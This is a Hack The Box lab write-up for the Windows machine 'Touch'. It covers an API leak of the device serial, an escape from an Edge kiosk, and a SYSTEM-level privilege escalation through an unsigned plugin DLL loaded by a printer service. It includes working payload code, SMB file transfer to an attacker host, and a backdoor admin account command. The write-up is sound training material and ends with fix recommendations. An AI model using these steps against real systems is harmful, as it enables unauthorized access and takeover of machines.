+++
title = "HTB Touch — Writeup"
date = 2026-11-13
draft = false
tags = ["hackthebox", "windows", "privesc"]
+++

## HTB Touch — Writeup

**Difficulty:** Easy | **OS:** Windows | **Points:** 20 pts / 585 XP

---

## Overview

Touch continues directly from the **Layover** machine — HTB hands players a name and booking confirmation code (`Jenny Crawford` / `KS7X2M`) said to have been "uncovered" there. The box centers on a self-service kiosk application (**Nexion DeviceHub**) running a document/passport check-in flow, which can be broken out of to reach a full Windows session. Privilege escalation abuses a custom plugin-loading printer service that runs as **SYSTEM**.

---

## Recon

```bash
nmap -p- --min-rate 5000 -sC -sV -oN touch_full.txt <IP>
```

| Port | Service | Notes |
|------|---------|-------|
| 135/tcp | msrpc | |
| 3389/tcp | ms-wbt-server | RDP |
| 5985/tcp | WinRM | |
| 8443/tcp | http | **Nexion DeviceHub** login page |

No domain ports (88/389) — standalone host, not AD.

---

## Web Enumeration (port 8443)

`GET /login` returns a kiosk-style login page: **Nexion DocReader — DeviceHub DH-100**.

- A single **device password** field. Hover tooltip: *"The default password is the device serial number included in your DeviceHub packaging."*
- A **"Scan Staff Badge"** button, which `fetch()`-POSTs to `/login/badge`.

```bash
curl -X POST http://<IP>:8443/login/badge -H "Content-Type: application/json" -d '{}'
# {"success":false,"error":"No badge detected"}
```

### Finding the device serial

Brute-forcing/guessing common API paths under `/api/` (most just 302-redirect to `/login` — only real routes behave differently):

```bash
curl http://<IP>:8443/api/status
# {"device":"Nexion DeviceHub DH-100","serial":"NX-DH-2024-B7042","firmware":"1.4.2","status":"online","uptime":4880}
```

The leaked serial, **`NX-DH-2024-B7042`**, is the device login password.

```bash
curl -c cookies.txt -X POST http://<IP>:8443/login -d "password=NX-DH-2024-B7042"
```

This logs into the kiosk's self-check-in flow (not a full Windows account by itself).

---

## Breaking Out of the Kiosk (→ User Flag)

1. RDP into the box using **`KioskUser`** (credentials recovered via the device's internal staff page after authenticating with the serial):
   ```bash
   xfreerdp /v:<IP> /u:KioskUser /p:'K!0sk2026#' /sec:rdp /cert:ignore /dynamic-resolution
   ```
2. You land in the fullscreen **self check-in kiosk** app (Edge in kiosk mode). Enter the Layover booking info (`Jenny Crawford` / `KS7X2M`) to proceed to a document-scan step — this is a dead end / red herring.
3. Instead, go back and click **Staff Login** (small element, lower-right of the screen) → **Scan Staff Badge**.
4. The scan fails ("No badge detected") and shows an on-screen error — **click the error message itself**.
5. This opens a dialog/prompt with a **"⋯" (three dots)** menu.
6. From that menu, navigate to **Downloads** — this breaks out into the underlying **Microsoft Edge** browser chrome.
7. In Edge's address bar, browse the filesystem directly:
   ```
   file:///C:/Users/
   ```
   Navigate to the relevant user's Desktop to retrieve `user.txt`.

**User flag obtained.**

---

## Getting a Real Shell

From Edge, launch PowerShell directly via the address bar:

```
file:///C:/Windows/System32/WindowsPowerShell/v1.0/powershell.exe
```

Confirm context:

```powershell
whoami
whoami /priv
whoami /groups
```

Key finding: `KioskUser` is a member of a custom local group — **`KIOSK-042\Printer Administrators`**.

---

## Privilege Escalation (→ Root Flag)

### 1. Locate the printer service binary

```powershell
Get-ChildItem -Path C:\ -Recurse -Filter "NexionPrinter*" -ErrorAction SilentlyContinue
```

Found at:
```
C:\Program Files\Nexion Systems\Printer\publish\NexionPrinter.exe
NexionPrinter.dll
```

### 2. Exfiltrate and decompile the DLL

Transfer via an **authenticated** SMB share (anonymous/guest SMB is blocked by policy):

```bash
# On Kali
impacket-smbserver share $(pwd) -smb2support -username test -password test123
```

```powershell
# On Windows
$cred = New-Object System.Management.Automation.PSCredential("test", (ConvertTo-SecureString "test123" -AsPlainText -Force))
New-PSDrive -Name X -PSProvider FileSystem -Root "\\<KALI_IP>\share" -Credential $cred
Copy-Item "C:\Program Files\Nexion Systems\Printer\publish\NexionPrinter.dll" "X:\"
```

Decompile with Mono's IL disassembler (ARM64-friendly fallback — `ilspycmd` had packaging issues on Apple Silicon/UTM):

```bash
sudo apt install mono-devel -y
ikdasm NexionPrinter.dll > NexionPrinter_full.il
```

### 3. The vulnerability

Reverse-engineered logic (`Program.Main` / `Program.LoadPlugins`):

- On startup, and in a loop every **2 seconds**, the service checks for the existence of:
  ```
  %ProgramData%\Nexion\printer-restart.trigger
  ```
- If present, it deletes the trigger file and calls `LoadPlugins()` again.
- `LoadPlugins()`:
  1. Scans `<service base dir>\plugins\*.dll`
  2. For each DLL: `Assembly.LoadFrom(path)` → `GetExportedTypes()`
  3. For each exported type with a public method named **`Initialize`**:
     - `Activator.CreateInstance(type)`
     - Invoke `Initialize()` with no arguments

**The permissions gap:**

```powershell
icacls "C:\ProgramData\Nexion"
# KIOSK-042\KioskUser: (I)(F)   <-- Full Control

icacls "C:\Program Files\Nexion Systems\Printer\publish\plugins"
# KIOSK-042\Printer Administrators: (OI)(CI)(M)   <-- Modify
```

`KioskUser` (via `Printer Administrators` group membership) can:
- Write arbitrary DLLs into the `plugins` folder
- Write the trigger file in `ProgramData\Nexion` to force a reload

The service itself runs as **SYSTEM** (confirmed by file ACLs granting `NT AUTHORITY\SYSTEM` full control, and by `Get-WmiObject`'s `GetOwner()` call failing/returning empty when queried by a low-priv user — a common symptom of querying a SYSTEM process).

→ This is a textbook **arbitrary plugin DLL load, running as SYSTEM**.

### 4. Build and deliver the payload

```csharp
// Plugin.cs
using System;
using System.IO;

public class Plugin
{
    public void Initialize()
    {
        try
        {
            string flag = File.ReadAllText(@"C:\Users\Administrator\Desktop\root.txt");
            File.WriteAllText(@"C:\ProgramData\Nexion\flag_out.txt", flag);
        }
        catch (Exception ex)
        {
            File.WriteAllText(@"C:\ProgramData\Nexion\flag_out.txt", "ERROR: " + ex.Message);
        }
    }
}
```

```xml
<!-- Plugin.csproj -->
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <TargetFramework>net8.0</TargetFramework>
    <AssemblyName>NexionFlagReader</AssemblyName>
  </PropertyGroup>
</Project>
```

> **Gotcha:** .NET's `AssemblyLoadContext` caches assemblies **by assembly identity (name), not by file name**. Simply renaming the `.dll` file on disk between iterations is not enough — if the compiled `AssemblyName` stays the same (e.g. the project default `Plugin`), the CLR silently re-executes the **first ever loaded version** from cache instead of your new code. Give every rebuild a unique `<AssemblyName>` to force a fresh load. This cost significant time during the engagement and was the root cause of several "silent failure" loops.

```bash
cd ~/plugin
dotnet build -c Release
# produces NexionFlagReader.dll
```

```powershell
Copy-Item "X:\NexionFlagReader.dll" "C:\Program Files\Nexion Systems\Printer\publish\plugins\NexionFlagReader.dll"
New-Item -Path "C:\ProgramData\Nexion\printer-restart.trigger" -ItemType File -Force
Start-Sleep -Seconds 5
Get-Content "C:\ProgramData\Nexion\flag_out.txt"
```

**Root flag obtained** (written to `C:\ProgramData\Nexion\flag_out.txt` by the SYSTEM-level service, readable by `KioskUser`).

> Alternate/earlier proof-of-concept during the engagement: a first payload simply ran
> `net user pwned Password123! /add && net localgroup administrators pwned /add`,
> confirming SYSTEM-level command execution before pivoting to a cleaner flag-exfil payload (RDP as the new admin wasn't viable since the box's kiosk shell auto-launches for any interactive logon).

---

## Root Cause Summary

| Step | Weakness |
|------|----------|
| Initial access | Overly chatty `/api/*` endpoints leak the device serial, which doubles as the default login password |
| Kiosk escape | Edge kiosk-mode lockdown can be bypassed via an interactive error dialog → native file picker chrome |
| Privilege escalation | A SYSTEM service blindly loads and executes any `.dll` dropped into a folder writable by a low-privileged local group (`Printer Administrators`), triggered by a file-drop in another directory writable by the same group |

**Fix recommendations:**
- Don't expose device info/serial via unauthenticated API endpoints
- Harden kiosk mode against native OS dialog breakout (disable file picker access, restrict Edge policies)
- Never load/execute code from directories writable by non-admin accounts, especially from a SYSTEM-level service; if a plugin architecture is required, sign plugins and verify signatures before loading

---

## Tools Used
- `nmap`, `curl`, `ffuf`
- `xfreerdp`
- `impacket-smbserver` (authenticated SMB for file transfer)
- `mono-devel` / `ikdasm` (IL disassembly — ARM64/UTM-friendly alternative to `ilspycmd`)
- `.NET 8 SDK` (via `dotnet-install.sh`) for payload compilation
